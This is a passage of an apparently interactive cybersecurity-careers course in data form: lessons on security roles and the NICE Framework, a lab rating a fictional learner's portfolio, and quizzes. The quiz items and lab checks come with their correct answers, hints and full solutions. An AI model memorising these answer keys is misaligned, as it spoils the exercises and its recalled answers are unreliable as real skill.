answer is right. The tab is finished after the fourth question."],learnHtml:"To finish, no task at all, but four questions. You have seen three days now. What did you like, and what would you never want to do? There is no score. Owen has done it as well, and was surprised.",answer:{steps:["Any answer is right.","The tab is finished after the fourth question."]},titleHtml:"Last tab of <strong>Talk</strong>: four questions to yourself. There is no wrong answer"}],flags:[],quiz:[{id:"q1",prompt:"What does an analyst in a security operations centre do most of the time?",options:["Attack other companies with permission","Lead negotiations with attackers about the price of the key","Decide which alarms are real, and write down why","Write malware for tests"],correct:2,explanation:"Most alarms are false. The skill is to find the few real ones, and to leave notes that others can use.",promptHtml:"What does an analyst in a security operations centre do most of the time?",optionsHtml:["Attack other companies with permission","Lead negotiations with attackers about the price of the key","Decide which alarms are real, and write down why","Write malware for tests"],explHtml:"Most alarms are false. The skill is to find the few real ones, and to leave notes that others can use."},{id:"q2",prompt:"Which part of the work of a penetration tester do beginners usually underestimate?",options:["How seldom one needs permission for a small test","The report and the talks with the customer","The number of tools","The dark room"],correct:1,explanation:"The customer pays for the report. A hole that nobody understands will not be repaired.",promptHtml:"Which part of the work of a penetration tester do beginners usually underestimate?",optionsHtml:["How seldom one needs permission for a small test","The report and the talks with the customer","The number of tools","The dark room"],explHtml:"The customer pays for the report. A hole that nobody understands will not be repaired."},{id:"q3",prompt:"How do you find out what a job really is?",options:["From the number of technical words in the first paragraph of the text","From the tasks, and by asking about a normal week","From the title","From the logo of the company"],correct:1,explanation:"Titles are not protected. The same word means one thing here and another thing next door.",promptHtml:"How do you find out what a job really is?",optionsHtml:["From the number of technical words in the first paragraph of the text","From the tasks, and by asking about a normal week","From the title","From the logo of the company"],explHtml:"Titles are not protected. The same word means one thing here and another thing next door."},{id:"q4",prompt:"Somebody likes to listen, to write and to put things in order, but does not want to program. Is there a place in security?",options:["Yes, for example in governance, risk and compliance","Only in the sales department","Only after ten years as an administrator","No, without programming nothing works"],correct:0,explanation:"Understanding technique helps everywhere. But whole fields live from people who ask well and write clearly.",promptHtml:"Somebody likes to listen, to write and to put things in order, but does not want to program. Is there a place in security?",optionsHtml:["Yes, for example in governance, risk and compliance","Only in the sales department","Only after ten years as an administrator","No, without programming nothing works"],explHtml:"Understanding technique helps everywhere. But whole fields live from people who ask well and write clearly."},{id:"q5",prompt:"What is the difference between security operations and incident response?",options:["Response is only done by the police","There is no difference, both words mean the same team in every company","Operations works only on paper","Operations sorts alarms, response takes over the real ones"],correct:3,explanation:"In small companies the same people do both. In large ones there are two teams with a clear handover.",promptHtml:"What is the difference between security operations and incident response?",optionsHtml:["Response is only done by the police","There is no difference, both words mean the same team in every company","Operations works only on paper","Operations sorts alarms, response takes over the real ones"],explHtml:"In small companies the same people do both. In large ones there are two teams with a clear handover."}],groups:[{title:"Three days",checks:["who","soc","real","pt","most","grc"]},{title:"Titles and roles",checks:["titles","nice","soc2","grc2"]},{title:"And you?",checks:["me"]}],walk:`<ol>
<li>Sorting Board: two cards for each field.</li>
<li>Early shift: check the holiday, note and suggest an exception, follow the plan, say what you know and what not, hand over in writing.</li>
<li><code>grep -c &#39;result=real&#39; ~/weeks/night-shift.log</code>: 2.</li>
<li>Tester: only in writing, two test accounts, stop at once, the rating stays and is explained.</li>
<li><code>sort -t, -k2 -n ~/weeks/penetration-tester.csv | tail -1</code>: write the report.</li>
<li>GRC: look at three examples, one page, exception with protection and end and name, two decisions.</li>
<li>Ninja: security operations. Engineer: GRC. Expert: hardly a security job.</li>
<li>Work Roles: Vulnerability Analysis, PD-WRL-007.</li>
<li>Defensive Cybersecurity, PD-WRL-001.</li>
<li>Security Control Assessment stands under Oversight and Governance, OG-WRL-012.</li>
<li>The last tab has no wrong answers.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Six fields of work, and what people do there</li>
<li>What typical decisions look like in three of them</li>
<li>Why job titles say so little, and what helps instead</li>
<li>How the NICE Framework describes work</li>
</ul>
<h2 id="s-not-one-job-but-many">Not one job, but many</h2>
<p>In films, security is one person with a hood. In reality it is a team in which most people never attack anything. These are six large fields:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Field</th>
<th>What people do</th>
<th>A typical question</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Security operations</strong></td>
<td>Watch alarms, sort them, write down cases. Often in shifts, in a <strong>SOC</strong> (security operations centre)</td>
<td>Is this alarm real?</td>
</tr>
<tr>
<td><strong>Incident response</strong></td>
<td>Come when it is real and large. Limit it, save evidence, lead</td>
<td>How far did he get?</td>
</tr>
<tr>
<td><strong>Penetration testing</strong></td>
<td>Look for holes with written permission, prove them, explain them</td>
<td>What could somebody do here?</td>
</tr>
<tr>
<td><strong>Security engineering</strong></td>
<td>Build and run the protection: sign-in, networks, logging</td>
<td>How do we make this safe for 900 people?</td>
</tr>
<tr>
<td><strong>Governance, risk, compliance</strong> (<strong>GRC</strong>)</td>
<td>Rules, risks, evidence, suppliers, auditors</td>
<td>Is that written down, and is it true?</td>
</tr>
<tr>
<td><strong>Application security</strong></td>
<td>Help developers to build safe programs</td>
<td>What could go wrong in this design?</td>
</tr>
</tbody></table></div>
<p>There are more: forensics, threat intelligence, awareness and training, protection of machines, cryptography, management. And in a small company, one person does a bit of everything.</p>
<p>You will often hear <strong>blue team</strong> for the people who defend and <strong>red team</strong> for those who attack to test. If both work together on purpose, it is called <strong>purple</strong>.</p>
<h2 id="s-three-days">Three days</h2>
<p><strong>In operations</strong>, you decide a lot, quickly, and you are never alone. Most alarms are false. The work consists of three things: check instead of believing, follow the plan when it gets serious, and write down everything, because in eight hours somebody else sits on your chair.</p>
<p><strong>In testing</strong>, you may attack, but only what is allowed in writing. You show as little as necessary, stop at once when something breaks, and spend a large part of the week writing. The report is what the customer pays for.</p>
<p><strong>In GRC</strong>, you talk, ask and write. You find out what is really true, make rules that people can follow, and help the management to decide. You do not need to program for it. But you must understand what the technical people tell you.</p>
<p>All three have something in common: <strong>writing clearly, being honest about what you do not know, and earning trust.</strong></p>
<p>The folder <code>~/weeks</code> has one example week of each. You can sort the activities by their minutes:</p>
<pre><code>sort -t, -k2 -n ~/weeks/soc-analyst.csv         -t, the comma separates, -k2 second column, -n as numbers
</code></pre>
<p>These are the weeks of three people, and no statistic. Ask others for theirs.</p>
<h2 id="s-titles-are-advertisement">Titles are advertisement</h2>
<p>Nobody checks what a company writes above an advertisement. <em>Security Engineer</em> can be a builder, a writer of rules or a helpdesk with a new sign. So:</p>
<ol>
<li><strong>Read the tasks</strong>, not the title. Which verbs stand there: watch, test, build, advise, write?</li>
<li><strong>Count.</strong> How many of the tasks are about security at all?</li>
<li><strong>Ask</strong> in the interview: &quot;What does a normal week look like?&quot;</li>
</ol>
<h2 id="s-common-names-for-work">Common names for work</h2>
<p>Because titles say so little, NIST has made a common language for work: the <strong>NICE Framework</strong>. It does not describe jobs, but <strong>work roles</strong>. A real job often consists of two or three of them.</p>
<p>It has 5 categories and 42 work roles (version 2.2.0 from April 2026). Every role has a number, such as PD-WRL-001, and lists of three kinds of statements:</p>
<ul>
<li><strong>Tasks</strong> (T): what is done</li>
<li><strong>Knowledge</strong> (K): what one must know for it</li>
<li><strong>Skills</strong> (S): what one must be able to do</li>
</ul>
<p><em>Penetration tester</em> does not stand there as a title. The task &quot;Perform authorized penetration testing on enterprise network assets&quot; belongs to a role with another name. You will find it. In the next lab, you use these lists for your own plan.</p>
<p>In Europe there is a relative, the <strong>ECSF</strong> of ENISA, with 12 role profiles.</p>
<h2 id="s-how-people-get-there">How people get there</h2>
<p>There is no single door. People come from the helpdesk, from administration, from software development, from the police, from law, from teaching, or with a degree. What they had in common: they could already do something, and they had begun to learn the rest on their own.</p>
<p>Some truths that belong to it:</p>
<ul>
<li>A first job in security is often not called so. A year at the helpdesk teaches you how people really work with computers.</li>
<li>Shifts and being on call are normal in some fields, and unknown in others. Ask.</li>
<li>Some fields need checks of your past, for example in the public sector.</li>
<li>Nobody can promise you a job. But you can make it easy for others to see what you can do. This is what the next labs are about.</li>
</ul>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://niccs.cisa.gov/tools/nice-framework" target="_blank" rel="noopener noreferrer">NICE Framework online, with all work roles (NICCS)</a></li>
<li><a href="https://www.nist.gov/itl/applied-cybersecurity/nice/nice-framework-resource-center/nice-framework-current-versions" target="_blank" rel="noopener noreferrer">NIST: NICE Framework, current versions</a></li>
<li><a href="https://www.enisa.europa.eu/topics/skills-and-competences/skills-development/european-cybersecurity-skills-framework-ecsf" target="_blank" rel="noopener noreferrer">ENISA: European Cybersecurity Skills Framework</a></li>
</ul>
`,module:"24-frameworks"},{schema_version:1,id:"12-skills-nice",title:"What can you really do?",summary:'"I know Linux" can mean anything. With the statements of the NICE Framework you look at a person like a professional: what did he read, what did he do once, what can he show? Then you turn the gaps into a plan for twelve weeks.',track:"core",difficulty:"beginner",estimated_minutes:50,tags:["nice framework","skills","knowledge","tasks","self-assessment","learning plan","jq"],objectives:["Tell task, knowledge and skill statements apart","Search the NICE Framework with jq","Rate a person by evidence and not by claims","Set a learning goal that can be checked","Write a plan that contains more practice than watching"],standards:{nist:["SP 800-181r1"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["risk","frames"],apps:["roles","terminal","lanes","dossier","files","editor","guide"],open:["roles"],banner:!1,notify:{title:"Be honest with me",body:"Owen: The early shift is what I want. Alison says that there may be a trial week. I have put everything that I have done so far into the folder owen. Could you look at it, and tell me honestly what is missing?",icon:"roles"},files:[{path:"/home/learner/owen/README",age:0,content:`What I have so far. Owen

signins/       my first own analysis
server.md      my server at home
network.md     what I learned about networks
talk.md        my talk for the office
letter.txt     Martin wrote this for me
learning.csv   what I did in the last weeks, in minutes
`},{path:"/home/learner/owen/signins/analysis.md",age:12,content:`# Failed sign-ins on the practice server

Data: auth.log of the practice server, 1 to 7 November, 4,212 lines
Question: does somebody guess passwords?

Result: 1,903 failed tries, 1,871 of them from two addresses. No success from there.
Method: grep, awk, sort, uniq. The script is count.sh, it can be repeated.
What I was not sure about: 32 failures from the office. I asked, it was a printer.
`},{path:"/home/learner/owen/signins/count.sh",age:12,mode:"755",content:`#!/bin/bash
# failed sign-ins for each address
grep 'Failed password' "$1" | grep -oE 'from [0-9.]+' | sort | uniq -c | sort -rn
`},{path:"/home/learner/owen/server.md",age:30,content:`# My server at home

- Debian on an old laptop, since August
- Sign-in only with a key, password sign-in is off
- Updates by themselves. I checked the log: it works
- Twice locked myself out. Now I keep a second window open when I change sshd_config
- Backup every Sunday to a disk that I unplug. Restored it once, on 4 October
`},{path:"/home/learner/owen/network.md",age:40,content:`# Networks

Copied from a page on the internet:

The OSI model has seven layers. TCP is connection-oriented. UDP is connectionless.
A switch works on layer 2, a router on layer 3.

TODO: understand subnets
`},{path:"/home/learner/owen/talk.md",age:20,content:`# Talk for the office, 29 October, 20 minutes

How false mails work, with five examples from our own mailbox. Eleven people were there.
Paige helped me with the slides.
Two colleagues reported a false mail in the week after.
`},{path:"/home/learner/owen/letter.txt",age:15,content:`On 14 September, while I was on holiday, Owen noticed that the mail service
behaved strangely. He called me at once, wrote down the times, and did not change anything.
It was the right thing to do. I had told him before how such a call works.

Martin Olson
`},{path:"/home/learner/owen/learning.csv",age:0,content:`week,topic,kind,minutes
41,packet analysis,video,95
41,linux,practice,120
42,packet analysis,video,110
42,sign-in logs,practice,180
43,networks,read,60
43,packet analysis,video,85
44,phishing talk,practice,150
44,windows events,video,130
45,sign-in logs,practice,140
45,windows events,video,120
46,networks,video,90
46,networks,read,45
`}],frames:{data:{nice:"~/nice/nice.json"},roles:{self:{title:"What Owen can show",lead:"Eight statements of the role Defensive Cybersecurity. For each one stands what Owen says. Look into his folder, and rate what is really there.",scale:[["0","No trace"],["1","Heard or read"],["2","Done once"],["3","Can show it"]],want:{S0866:["3"],K0744:["3"],T1428:["2"],K0783:["2"],K0689:["1"],S0874:["1"],T1112:["0"],S0572:["0"]},proof:{S0866:'Owen: "I can read logs."\n\nLook into `~/owen/signins`.',K0744:'Owen: "I know Linux quite well."\n\nLook into `~/owen/server.md`.',T1428:'Owen: "I know whom to call."\n\nLook into `~/owen/letter.txt`.',K0783:'Owen: "I know how phishing works."\n\nLook into `~/owen/talk.md`.',K0689:'Owen: "I know networks, too."\n\nLook into `~/owen/network.md`.',S0874:'Owen: "I am doing packet analysis at the moment."\n\nLook into `~/owen/learning.csv`. What kind of learning was it?',T1112:'Owen: "I have not done that yet."',S0572:'Owen: "What is a host-based intrusion?"'},yes:{S0866:"Own data, a question, a result, a script that others can run, and an honest doubt. That is a proof.",K0744:"He runs a server, has broken it and repaired it, and has tested a backup.",T1428:"Once, and well done. With somebody behind him who had explained it.",K0689:"Copied text, and an open TODO. That is a beginning, no more.",S0874:"290 minutes of video, and not a single packet of his own.",S0572:"It is good that he says so."},no:{S0866:"Look at both files in the folder. Could a stranger repeat it and check it?",K0744:"Since August, with mistakes and repairs, and a restored backup. Is that only once?",T1428:"It happened one time, and it is confirmed by Martin.",K0783:"One talk, with help. That is more than reading, and less than routine.",K0689:"Read the first line of the file. Whose words are these?",S0874:"Filter his list for packet analysis. Which kind stands there?",T1112:"He says it himself.",S0572:"He does not know the word yet."}}},lanes:[{id:"tks",title:"Task, knowledge, skill",lead:"Nine statements from the NICE Framework. What kind is each one?",cols:[{id:"T",t:"Task",sub:"What is done"},{id:"K",t:"Knowledge",sub:"What one must know"},{id:"S",t:"Skill",sub:"What one can do with it"}],count:!1,cards:[{id:"t1",t:"Document cybersecurity incidents",want:"T",no:"Somebody gets this as an order: do it."},{id:"t2",t:"Prepare audit reports",want:"T",no:"At the end there is a result on the table."},{id:"t3",t:"Remove malware",want:"T",no:"A piece of work with an end."},{id:"k1",t:"... of cybersecurity laws and regulations",want:"K",no:"One can learn it from a book."},{id:"k2",t:"... of computer networking protocols",want:"K",no:"One can explain it without doing anything."},{id:"k3",t:"... of cyber attack stages",want:"K",no:"One can know the stages without ever having seen an attack."},{id:"s1",t:"... in performing log file analysis",want:"S",no:"Reading about it does not help. One must have done it."},{id:"s2",t:"... in communicating in writing",want:"S",no:"It is learned by doing, again and again."},{id:"s3",t:"... in reading signatures",want:"S",no:"The word in shows it: one is good IN something."}]},{id:"weeks",title:"Twelve weeks",lead:"Owen has five hours a week until the trial week. Put his ideas into the plan. Each step needs the one before it.",cols:[{id:"a",t:"Weeks 1 to 4",sub:"Close the basics"},{id:"b",t:"Weeks 5 to 8",sub:"Use them"},{id:"c",t:"Weeks 9 to 12",sub:"Show them"},{id:"n",t:"Not now",sub:"Good","but later":null}],count:!1,cards:[{id:"sub",t:"Networks: calculate ten subnets by hand, explain a handshake to Lily",want:"a",no:"Without the basics of networks, he will not understand a single packet."},{id:"cap",t:"Record the traffic of his own server, and find his own sign-in in it",want:"b",no:"First the basics of networks, then his own packets."},{id:"ev",t:"Windows events: repeat the lab with sign-ins until it works without hints",want:["a","b"],no:"This is a basis for the alarms."},{id:"rule",t:"Write a rule for his own logs, and count its false alarms",want:"b",no:"He needs logs that he understands, and time to show the result afterwards."},{id:"write",t:"Write down two cases, and let Alison read them",want:"c",no:"First he needs something to write about."},{id:"day",t:"Practice day: ten alarms in two hours, with notes for the next shift",want:"c",no:"This is the rehearsal. It comes at the end."},{id:"exploit",t:"Learn to write own exploits",want:"n",no:"Exciting, but the early shift does not need it."},{id:"ten",t:"Watch 60 hours of video about ten different tools",want:"n",no:"He has watched enough. What does he do with his hands?"}]}]},risk:{dossier:{title:"From knowing to showing",judge:"Your advice",empty:"Choose a question.",items:[{id:"goal",name:"A good goal",sub:"Owen has written three",tabs:[{t:"His goals",body:`A: "Get better at networks."

B: "By 20 December I can record the traffic of my server and explain every packet of a sign-in to Lily, without notes."

C: "Become the best analyst of the country."`}],ask:[{id:"d",label:"Which goal helps him?",options:["A","B","C"],want:["B"],yes:"A day, an action, and somebody who can judge it. On 20 December he knows whether he has reached it.",no:"On which day will he know whether he has reached it, and how?"}]},{id:"skill",name:"Turn knowledge into a skill",sub:"K0689: networks",tabs:[{t:"Owen",body:'"I have read the chapter about networks three times now. What else can I do?"'}],ask:[{id:"d",label:"What do you recommend?",options:["Read it a fourth time, slowly","Look for a better book","Draw the network of your flat, predict what a command will show, and then run it"],want:["Draw the network of your flat, predict what a command will show, and then run it"],yes:"Predict first, then look. When you are wrong, you learn the most.",no:"Which of these three produces a mistake from which he can learn?"}]},{id:"missing",name:"Something is missing",sub:"The advertisement wants ten things, Owen has six",tabs:[{t:"Owen",body:'"Then I do not need to apply at all. Or I say that I can do everything. The others do that too."'}],ask:[{id:"d",label:"What do you say?",options:["Do not apply before you have all ten","Say that you can do everything, you will learn it quickly","Apply. Show the six, and say what you are doing about the others"],want:["Apply. Show the six, and say what you are doing about the others"],yes:"Hardly anybody has everything. And a small lie comes out in the first interview, or in the first week.",no:"What happens in the interview when they ask about number seven?"}]}]}}},checks:[{id:"roles",title:"How many work roles does the NICE Framework have?",detail:"`~/nice/nice.json`, or the page *About* in **Work Roles**",type:"answer_submitted",prompt:"Number",accept:["42"],see:{t:"Three kinds of statements",id:"s-three-kinds-of-statements"},near:[{k:"ans",v:"5",html:"These are the categories. How many roles?"},{k:"ans",v:"2211",html:"These are all single statements together. How many roles?"},{k:"prog",name:"jq"}],hints:["The list is called <code>work_roles</code>.","<code>jq &#39;.work_roles | length&#39; ~/nice/nice.json</code>","There are <strong>42</strong>."],learnHtml:"Before you judge a person, look at the measure. The list of the work roles lies here as JSON, made from the official file of NIST. You know <code>jq</code> from the module about text, so ask it yourself.",answer:{v:"42"},titleHtml:"How many work roles does the NICE Framework have?",detailHtml:"<code>~/nice/nice.json</code>, or the page <em>About</em> in <strong>Work Roles</strong>"},{id:"pd",title:"How many of them belong to the category `PD`, Protection and Defense?",type:"answer_submitted",prompt:"Number",accept:["7","seven"],see:{t:"Three kinds of statements",id:"s-three-kinds-of-statements"},near:[{k:"ans",v:"42",html:"These are all of them. Choose only PD."},{k:"prog",name:"jq"}],hints:["Every role has a field <code>category</code>.","<code>select(.category == &quot;PD&quot;)</code> lets only these through. Collect them in brackets, then count.","<code>jq &#39;[.work_roles[] | select(.category == &quot;PD&quot;)] | length&#39; ~/nice/nice.json</code> gives <strong>7</strong>."],learnHtml:"Owen wants to go to the early shift: watch, notice, react. This is the category Protection and Defense. How many roles does it have? With <code>select</code> you take only the entries that fit.",answer:{v:"7"},titleHtml:"How many of them belong to the category <code>PD</code>, Protection and Defense?"},{id:"max",title:"Which role of the category `PD` has the most knowledge statements?",type:"answer_submitted",prompt:"Name of the role",accept:["defensive cybersecurity","PD-WRL-001"],see:{t:"Three kinds of statements",id:"s-three-kinds-of-statements"},near:[{k:"ans",v:"security control assessment",html:"This one has the most of all 42. But it belongs to OG. Look only at PD."},{k:"prog",name:"jq"}],hints:["Print the number and the name, then sort.","<code>jq -r &#39;.work_roles[] | select(.category == &quot;PD&quot;) | &quot;\\(.knowledge) \\(.name)&quot;&#39; ~/nice/nice.json | sort -n</code>","<strong>Defensive Cybersecurity</strong>, with 124. This is the role behind the early shift."],learnHtml:"Each of these seven roles needs another amount of knowledge. The numbers stand in the field <code>knowledge</code>. Which one has the most? It is no accident that it is the role in which everything comes together.",answer:{v:"defensive cybersecurity"},titleHtml:"Which role of the category <code>PD</code> has the most knowledge statements?"},{id:"tks",title:"Task, knowledge or skill? Sort the first board on the **Sorting Board**",type:"simulated_state",condition:"lane.tks == ok",see:{t:"Three kinds of statements",id:"s-three-kinds-of-statements"},near:[{k:"if",cond:"lane.tks.n >= 7",html:"Nearly. Look at the little word: of, or in?"}],hints:["A verb at the beginning is an order.","Knowledge <em>of</em> something. Skill <em>in</em> something.","Document, Prepare, Remove: Task. All three with <code>of</code>: Knowledge. All three with <code>in</code>: Skill."],learnHtml:"Three kinds of sentences, and they are easy to tell apart as soon as you know the little words. The difference matters: one you can read, one you must practise, and one is given to you as work.",answer:{steps:["Document, Prepare, Remove: Task.","All three with <code>of</code>: Knowledge.","All three with <code>in</code>: Skill."]},titleHtml:"Task, knowledge or skill? Sort the first board on the <strong>Sorting Board</strong>"},{id:"look",title:"Now Owen. Read his analysis, the letter of Martin and his notes about networks",detail:"Folder `~/owen`",type:"simulated_state",condition:"read(/home/learner/owen/signins/analysis.md) && read(/home/learner/owen/letter.txt) && read(/home/learner/owen/network.md)",see:{t:"Four steps of a skill",id:"s-four-steps-of-a-skill"},near:[{k:"if",cond:"read(/home/learner/owen/signins/analysis.md)",html:"Now the letter of Martin, and the notes about networks."},{k:"prog",name:"cat"}],hints:["The files are in <code>~/owen</code>. The README explains them.","<code>cat ~/owen/signins/analysis.md</code>, <code>cat ~/owen/letter.txt</code>, <code>cat ~/owen/network.md</code>"],learnHtml:"Now the folder of Owen. He has collected everything, good and less good. Read three of the files completely. Ask for each one: could a stranger see from this that he can do it?",answer:{cmds:["cat ~/owen/signins/analysis.md","cat ~/owen/letter.txt","cat ~/owen/network.md"]},titleHtml:"Now Owen. Read his analysis, the letter of Martin and his notes about networks",detailHtml:"Folder <code>~/owen</code>"},{id:"practice",title:"How many minutes of his learning were practice, and not reading or videos?",detail:"`~/owen/learning.csv`",type:"answer_submitted",prompt:"Minutes",accept:["590"],see:{t:"Four steps of a skill",id:"s-four-steps-of-a-skill"},near:[{k:"ans",v:"1325",html:"These are all minutes together. Only the lines with practice."},{k:"prog",name:"awk"},{k:"prog",name:"grep"}],hints:["<code>awk -F,</code> splits at the comma. <code>$3</code> is the kind, <code>$4</code> are the minutes.","A condition before the brackets chooses the lines: <code>$3 == &quot;practice&quot; {n += $4}</code>","<code>awk -F, &#39;$3 == &quot;practice&quot; {n += $4} END {print n}&#39; ~/owen/learning.csv</code> gives <strong>590</strong>."],learnHtml:"He has written down what he learned in six weeks, with minutes. The third column says how: video, read or practice. Add up only the practice. This number tells you more than every sentence about diligence.",answer:{v:"590"},titleHtml:"How many minutes of his learning were practice, and not reading or videos?",detailHtml:"<code>~/owen/learning.csv</code>"},{id:"packet",title:"And how many minutes of *packet analysis* has he only watched?",type:"answer_submitted",prompt:"Minutes",accept:["290"],see:{t:"Four steps of a skill",id:"s-four-steps-of-a-skill"},near:[{k:"ans",v:"95",html:"This is one line. Add up all three."},{k:"prog",name:"awk"},{k:"prog",name:"grep"}],hints:["Column 2 is the topic, column 3 the kind.","Connect two conditions with <code>&amp;&amp;</code>.","<code>awk -F, &#39;$2 == &quot;packet analysis&quot; &amp;&amp; $3 == &quot;video&quot; {n += $4} END {print n}&#39; ~/owen/learning.csv</code> gives <strong>290</strong>. And not one minute of practice."],learnHtml:"&quot;I am doing packet analysis at the moment&quot;, says Owen. That is true, in a way. Look at how he does it. You need two conditions this time.",answer:{v:"290"},titleHtml:"And how many minutes of <em>packet analysis</em> has he only watched?"},{id:"rate",title:"Rate the eight statements in **Work Roles**, tab *What Owen can show*",type:"simulated_state",condition:"self.n == 8",see:{t:"Four steps of a skill",id:"s-four-steps-of-a-skill"},near:[{k:"if",cond:"self.n >= 6",html:"Nearly. Look for the red text."},{k:"if",cond:"self.K0689 == 2 || self.K0689 == 3",html:"Read the first line of network.md again. Whose words are these?"}],hints:["In <code>Work Roles</code>, choose the tab <code>What Owen can show</code>.","Could a stranger repeat it? Then it is the highest step. Did it happen one time? Copied text or videos? Then it is lower.","S0866 and K0744: <code>Can show it</code>. T1428 and K0783: <code>Done once</code>. K0689 and S0874: <code>Heard or read</code>. T1112 and S0572: <code>No trace</code>."],learnHtml:"Now the verdict. Eight statements, and to each of them stands what Owen says. Do not believe him, and do not believe your sympathy either. Look at the proof in the folder, then choose one of the four steps.",answer:{steps:["S0866 and K0744: <code>Can show it</code>.","T1428 and K0783: <code>Done once</code>.","K0689 and S0874: <code>Heard or read</code>.","T1112 and S0572: <code>No trace</code>."]},titleHtml:"Rate the eight statements in <strong>Work Roles</strong>, tab <em>What Owen can show</em>"},{id:"advice",title:"Give Owen three pieces of advice in **From knowing to showing**",type:"simulated_state",condition:"case.solved == 3",see:{t:"From reading to doing",id:"s-from-reading-to-doing"},near:[{k:"if",cond:"case.solved == 2",html:"Two are right. One is left."},{k:"if",cond:"case.goal == open",html:"On which day will he know whether he has reached it?"}],hints:["Open <code>From knowing to showing</code>.","Which goal has a day? Which exercise can go wrong? And which application survives the second question?","Goal <code>B</code>. Draw the network, predict, then run it. Apply, show the six, and say what you are doing about the others."],learnHtml:"Owen has three questions, and behind each of them is a mistake that many people make: wishes instead of goals, reading instead of doing, and the choice between hiding and boasting. Give him answers that help him on Monday.",answer:{steps:["Goal <code>B</code>.","Draw the network, predict, then run it.","Apply, show the six, and say what you are doing about the others."]},titleHtml:"Give Owen three pieces of advice in <strong>From knowing to showing</strong>"},{id:"weeks",title:"Twelve weeks until the trial. Sort his ideas on the second board",type:"simulated_state",condition:"lane.weeks == ok",see:{t:"Goals that you can check",id:"s-goals-that-you-can-check"},near:[{k:"if",cond:"lane.weeks.exploit == a || lane.weeks.exploit == b || lane.weeks.exploit == c",html:"Ask yourself what he will do in the trial week: read alarms, or write exploits?"},{k:"if",cond:"lane.weeks.n >= 6",html:"Nearly. Look at the red cards."}],hints:["What must he be able to do before he can understand his own packets?","Exploits are exciting, but the early shift does not need them. And videos he has had enough.","1 to 4: networks, Windows events. 5 to 8: record the traffic, write a rule. 9 to 12: write down cases, practice day. Not now: exploits, 60 hours of video."],learnHtml:"Five hours a week, twelve weeks. Owen has eight ideas, and he wants to begin with the most exciting one. Bring order into it: first the basics, then use them, then show them. And two things do not belong into this plan at all.",answer:{steps:["1 to 4: networks, Windows events. 5 to 8: record the traffic, write a rule. 9 to 12: write down cases, practice day.","Not now: exploits, 60 hours of video."]},titleHtml:"Twelve weeks until the trial. Sort his ideas on the second board"},{id:"plan",title:"Write his first goal into `~/owen/plan.md`: with a date, the number of one statement, and the word *show*",detail:"For example S0874, and a day in the form 2026-12-20",type:"simulated_state",condition:"has(/home/learner/owen/plan.md, /20\\d\\d-\\d\\d-\\d\\d/) && has(/home/learner/owen/plan.md, /\\b[TKS]\\d{4}\\b/) && has(/home/learner/owen/plan.md, /show/i)",see:{t:"Goals that you can check",id:"s-goals-that-you-can-check"},near:[{k:"if",cond:"exists(/home/learner/owen/plan.md) && !has(/home/learner/owen/plan.md, /20\\d\\d-\\d\\d-\\d\\d/)",html:"A day is missing. Write it as 2026-12-20."},{k:"if",cond:"exists(/home/learner/owen/plan.md) && !has(/home/learner/owen/plan.md, /[TKS]\\d{4}/)",html:"The number of a statement is missing, for example S0874."},{k:"if",cond:"exists(/home/learner/owen/plan.md)",html:"Who will see it? Use the word show."},{k:"prog",name:"echo"}],hints:["The file is called <code>~/owen/plan.md</code>.","A sentence with a date such as 2026-12-20, a number such as S0874, and the word show.","<code>echo &#39;By 2026-12-20 I show Lily a sign-in in my own traffic, without notes (S0874).&#39; &gt; ~/owen/plan.md</code>"],learnHtml:"Write the first goal down, so that it is real. One sentence is enough. It needs a day, an action that somebody can see, and the number of the statement, so that Alison knows what it is about.",answer:{cmds:["echo 'By 2026-12-20 I show Lily a sign-in in my own traffic, without notes (S0874).' > ~/owen/plan.md"]},titleHtml:"Write his first goal into <code>~/owen/plan.md</code>: with a date, the number of one statement, and the word <em>show</em>",detailHtml:"For example S0874, and a day in the form 2026-12-20"}],flags:[],quiz:[{id:"q1",prompt:'"Skill in performing network traffic analysis". How do you get it?',options:["By analysing traffic yourself, again and again","By watching how experts do it, for many hours","By buying the right program","By reading about it until you can repeat it"],correct:0,explanation:"Knowledge comes from reading and listening. A skill comes from doing, with feedback.",promptHtml:"&quot;Skill in performing network traffic analysis&quot;. How do you get it?",optionsHtml:["By analysing traffic yourself, again and again","By watching how experts do it, for many hours","By buying the right program","By reading about it until you can repeat it"],explHtml:"Knowledge comes from reading and listening. A skill comes from doing, with feedback."},{id:"q2",prompt:"What is the best proof that somebody can read logs?",options:["A certificate of attendance from a two-day event","An own analysis that a stranger can repeat",'The sentence "very good knowledge of log analysis"',"A list of 14 log programs"],correct:1,explanation:"A stranger can read it, repeat it and ask questions about it. Everything else is a claim.",promptHtml:"What is the best proof that somebody can read logs?",optionsHtml:["A certificate of attendance from a two-day event","An own analysis that a stranger can repeat","The sentence &quot;very good knowledge of log analysis&quot;","A list of 14 log programs"],explHtml:"A stranger can read it, repeat it and ask questions about it. Everything else is a claim."},{id:"q3",prompt:"Which learning goal is written well?",options:["By 20 December I find every failed sign-in in a Windows log without hints, and show it to Martin","Become a security expert as soon as possible","Every day a little bit","Learn more about Windows"],correct:0,explanation:"It has a day, an action, a limit and somebody who sees it. So you know whether it is done.",promptHtml:"Which learning goal is written well?",optionsHtml:["By 20 December I find every failed sign-in in a Windows log without hints, and show it to Martin","Become a security expert as soon as possible","Every day a little bit","Learn more about Windows"],explHtml:"It has a day, an action, a limit and somebody who sees it. So you know whether it is done."},{id:"q4",prompt:"You fulfil six of ten points in an advertisement. What do you do?",options:["Apply only if nobody else does","Wait for a year","Write that you fulfil all ten","Apply, show the six, and be open about the rest"],correct:3,explanation:"Many advertisements describe a person who does not exist. Honest gaps with a plan are better than claims that fall apart after two questions.",promptHtml:"You fulfil six of ten points in an advertisement. What do you do?",optionsHtml:["Apply only if nobody else does","Wait for a year","Write that you fulfil all ten","Apply, show the six, and be open about the rest"],explHtml:"Many advertisements describe a person who does not exist. Honest gaps with a plan are better than claims that fall apart after two questions."},{id:"q5",prompt:"What is a work role in the NICE Framework?",options:["A job title that every company must use","A group of tasks with the knowledge and skills for them","A salary level","The rank of a person in the security team, from 001 to 017"],correct:1,explanation:"One real job can contain two or three work roles, and one role can be shared by several people.",promptHtml:"What is a work role in the NICE Framework?",optionsHtml:["A job title that every company must use","A group of tasks with the knowledge and skills for them","A salary level","The rank of a person in the security team, from 001 to 